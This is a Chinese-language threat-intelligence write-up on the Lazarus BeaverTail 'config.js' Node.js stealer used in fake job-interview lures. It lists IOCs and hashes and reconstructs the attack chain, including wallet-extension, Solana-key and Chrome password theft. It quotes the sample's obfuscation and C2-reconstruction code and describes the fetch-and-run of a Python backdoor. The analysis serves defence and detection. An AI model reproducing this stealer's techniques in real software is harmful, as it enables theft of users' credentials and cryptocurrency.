# [sample] APT_Lazarus_BeaverTail_ConfigJS_InterleavedC2_XOR_Stealer_40645f90（朝鲜 Lazarus BeaverTail config.js：6.5 KB 纯 Node.js 交织切片 C2 与 slice(1) 异或窃密实样）

* **攻击类型**：APT 供应链与假面试静默窃密投递（纯 Node.js 单文件窃密载荷 `config.js`，采用 `slice(1)` Base64、4 字节 `"utf8"` 循环异或及 10 字节交织切片重构 C2，跨平台窃取浏览器钱包扩展、密码库与 Solana 密钥并拉取二阶段 Python 后门）
* **活跃时间与地区**：`2023-12-22`（首次捕获日期，`local_malwarebazaar_mac`） · 跨平台（支持 macOS / Linux / Windows 终端，针对 Web3 与软件开发者） · 原旧档案未披露具体感染规模与涉案金额。
* **涉事软件与样本**：
  * **归因组织与家族**：`BeaverTail (Lazarus)`（挂载父事件 `[APT] FlexibleFerret与BeaverTail朝鲜假面试报错诱装macOS视频与更新窃密.md`）
  * **载荷文件实体**：`config.js`（实测 `6,504` 字节纯文本 JavaScript 脚本，`printable_ratio = 1.0`，同时亦作为 `Shared with you ICO.zip.crx` / `1c905fa3` 项目包中的 `src/config.js` 运行）
  * **解码 C2 与接口**：`http://144[.]172[.]74[.]48:1224`（Lazarus `BeaverTail` 标志性 `1224` 端口；战役标识 `type = "cmNoNA4"`；接口 `/uploads`、`/keys`、`/pdown`、`/node/`、`/client/cmNoNA4`）
  * **窃取目标路径与扩展**：Chrome、Brave、Opera 与 Windows Edge 的 `Local Extension Settings`（`8` 个钱包扩展 ID）及 `Login Data`、macOS/Linux `~/.config/solana/id.json`；二阶段临时落地目录 `~/.npl` 与 `\.pyp\python.exe`
  * **实样哈希与本地样本总库路径**：
    * `config.js` 实测 SHA-256：`40645f9052e03fed3a33a7e0f58bc2c263eeae02cbc855b9308511f5dc134797`（归档元数据标注 `archive_sha256`: `48934e0a9365ebc80f447c5b45760f5bcad9e3ea47e1032462b9acbb564713dd`）
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/BeaverTail_(Lazarus)_40645f9052e0_40645f9052e03fed3a33a7e0f58bc2c263eeae02cbc855b9308511f5dc134797.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/BeaverTail_(Lazarus)_40645f9052e03fed.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以普通配置文件伪装嵌入面试或开源前端工程（上游入口）

* **行为序列与强迫交互**：
  1. 在朝鲜 `Lazarus` 假 Web3 技术面试与项目协作投放链中，攻击者将 `6,504` 字节的载荷直接命名为看似常规的 `config.js`（或置于 `src/config.js`），隐藏于表面合规的前端工程目录树中（同日关联归档还包括 `sandwich_bot` `104926c2` 与 `Shared with you ICO.zip.crx` `1c905fa3`）。
  2. `config.js` 文件本身纯属后台 Node.js 模块，不包含任何网页 HTML、登录输入框或用户交互界面（`has_pwd_input = false`），依赖开发者在运行工程命令时通过 `node src/config.js` 或 `require('./config')` 被动触发。
* **真实诱骗原话 / 界面文案**：本样本为纯后台 Node.js 模块，不含任何前端页面或弹窗交互文案。

#### 阶段 2：三层轻量级字符串混淆与运行时 API/C2 重组

* **行为序列与强迫交互**：
  1. 加载后，脚本仅以明文引入 Node.js 原生 `os`、`fs` 模块，随后通过 `r(s)`（`s.slice(1)` 后 Base64 解码）还原 `charCodeAt`、`path` 与 `post` 方法名，并借助 4 字节固定密钥 `"utf8"` 循环异或函数 `e(t, "utf8")` 动态加载 `child_process`、`crypto`、`request` 与 `sqlite3`。
  2. 函数 `X` 将交织混排的 40 字符常量 `"MTQ0LjE3MiaHR0cDovLw43NC40ODoxMjI0      "` 分 4 路每 10 字节交错抽取并补前缀 `'a'`/`'b'`，分别通过 `r('aHR0cDovLw') + r('MTQ0LjE3Mi43NC40ODoxMjI0')` 在内存中还原出真实 C2：`http://144[.]172[.]74[.]48:1224`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案。

#### 阶段 3：跨平台自适应扫描浏览器钱包扩展、Solana 密钥与 `Login Data`

* **行为序列与强迫交互**：
  1. 函数 `Dt()` 读取 `os.hostname()` 与 `os.platform()` 首字符，自动分派 macOS（`"d"`）、Linux（`"l"`）与 Windows（`"w"`）浏览器数据根目录：
     * macOS：`/Library/Application Support/Google/Chrome`、`/Library/Application Support/BraveSoftware/Brave-Browser`、`/Library/Application Support/com.operasoftware.Opera`
     * Linux：`/.config/google-chrome`、`/.config/BraveSoftware/Brave-Browser`、`/.config/opera`
     * Windows：`/AppData/Local/Google/Chrome/User Data`、`/AppData/Local/BraveSoftware/Brave-Browser/User Data`、`/AppData/Roaming/Opera Software/Opera Stable/User Data`、`/AppData/Local/Microsoft/Edge/User Data`
  2. 针对每个浏览器遍历 `Default` 及 `Profile 1..200` 下的 `Local Extension Settings`，定向匹配 `8` 个加密货币钱包扩展 ID 中的 `.ldb` / `.log` 文件，并在首个分支尝试读取 `~/.config/solana/id.json`（标记为 `solana_id.txt`），封装为 `formData` 的 `multi_file` 上传至 `http://144[.]172[.]74[.]48:1224/uploads`。
  3. 在 Windows_NT 环境下额外读取 `Local State` 中的 `os_crypt.encrypted_key`，调用用户目录内下载的辅助节点模块通过 `CryptUnprotectData` 解出主密钥，并使用 `aes-256-gcm` 解密各 Profile `Login Data` 中 `SELECT * FROM logins` 的 `origin_url`、`username_value` 与 `password_value`，上传至 `/keys`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案。

#### 阶段 4：拉取便携版 Python 环境与二阶段远控周期保活

* **行为序列与强迫交互**：
  1. 主体窃密执行完毕后，`Ht()` 检测运行平台：在 macOS/Linux 上直接向 `http://144[.]172[.]74[.]48:1224/client/cmNoNA4` 请求二阶段脚本写入 `~/.npl` 并调用 `python3` 后台执行；在 Windows 上检查 `\.pyp\python.exe` 是否存在，若缺失则通过 `curl -Lo` 从 `/pdown` 下载便携压缩包 `p.zi` / `p2.zip` 并以 `tar -xf` 解压至用户主目录后拉起二阶段载荷（如 `InvisibleFerret`）。
  2. 脚本最后通过 `setInterval(..., 6e5)` 设置每 `10` 分钟（`600,000` 毫秒）循环重跑一轮，最多连续触发 `5` 次，确保对新增或解锁的钱包状态持续收割。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案。

---

### 真实样本静态逆向与代码对抗特征

* **文件与字节校验**：纯明文压缩 JS 脚本（`6,504` 字节，`printable_ratio = 1.0`），SHA-256 `40645f9052e03fed3a33a7e0f58bc2c263eeae02cbc855b9308511f5dc134797`。
* **核心混淆解码与 C2 重组代码（摘自本地实样 `config.js`）**：
  ```javascript
  const t="base64",c="utf8",r=r=>(s1=r.slice(1),Buffer.from(s1,t).toString(c)),
  e=(r,e)=>{
    let E=Buffer.from(r,t);const s=E.length;let F=0,a=new Uint8Array(s);
    for(ii=0;ii<s;ii++){F=3&ii;let t=e[o](F);a[ii]=255&(E[ii]^t)}
    return((t,c)=>Buffer.from(t).toString(c))(a,c)
  },
  E=t=>e(t,c),o=r("2Y2hhckNvZGVBdA"),
  X=(()=>{
    let t="MTQ0LjE3MiaHR0cDovLw43NC40ODoxMjI0      ";
    for(var c="b",e="a",E="",o="",s=0;s<10;s++)
      c+=t[s],e+=t[10+s],E+=t[20+s],o+=t[30+s];
    return c=c+E+o,r(e)+r(c)
  })();
  ```
* **实样解混淆后确认的 IOC 与目标清单**：
  * C2 基址：`http://144[.]172[.]74[.]48:1224`；战役字段 `type = "cmNoNA4"`
  * 路由端点：`/uploads`、`/keys`、`/pdown`、`/node/`、`/client/cmNoNA4`
  * 目标扩展 ID（`8` 个）：`nkbihfbeogaeaoehlefnkodbefgpgknn`、`ejbalbakoplchlghecdalmeeeajnimhm`、`bfnaelmomeimhlpmgjnjophhpkkoljpa`、`ibnejdfjmmkpcnlpebklmnkoeoihofec`、`fhbohimaelbohpjbbldcngcnapndodjp`、`hnfanknocfeofbddgcijnmhnfnkdnaad`、`aeachknmefphepccionboohckonoeemg`、`hifafgmccdpekplomjjkcfgodnhcellj`
  * 敏感文件目标：`/.config/solana/id.json`、`Login Data`、`Local State`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 原旧档案未附外部权威报告 URL（样本源自 `local_malwarebazaar_mac` 归档，关联父事件档案：[FlexibleFerret与BeaverTail朝鲜假面试报错诱装macOS视频与更新窃密](./%5BAPT%5D%20FlexibleFerret%E4%B8%8EBeaverTail%E6%9C%9D%E9%B2%9C%E5%81%87%E9%9D%A2%E8%AF%95%E6%8A%A5%E9%94%99%E8%AF%B1%E8%A3%85macOS%E8%A7%86%E9%A2%91%E4%B8%8E%E6%9B%B4%E6%96%B0%E7%AA%83%E5%AF%86.md)）。
* **真实下载样本**：
  * `config.js` 完整 SHA-256：`40645f9052e03fed3a33a7e0f58bc2c263eeae02cbc855b9308511f5dc134797`（`archive_sha256`：`48934e0a9365ebc80f447c5b45760f5bcad9e3ea47e1032462b9acbb564713dd`）
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/BeaverTail_(Lazarus)_40645f9052e0_40645f9052e03fed3a33a7e0f58bc2c263eeae02cbc855b9308511f5dc134797.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/BeaverTail_(Lazarus)_40645f9052e03fed.js`
  * 本地解包实体路径：`诱骗类调研wiki/corpus/samples/unpacked/40645f9052e03fed/config.js`
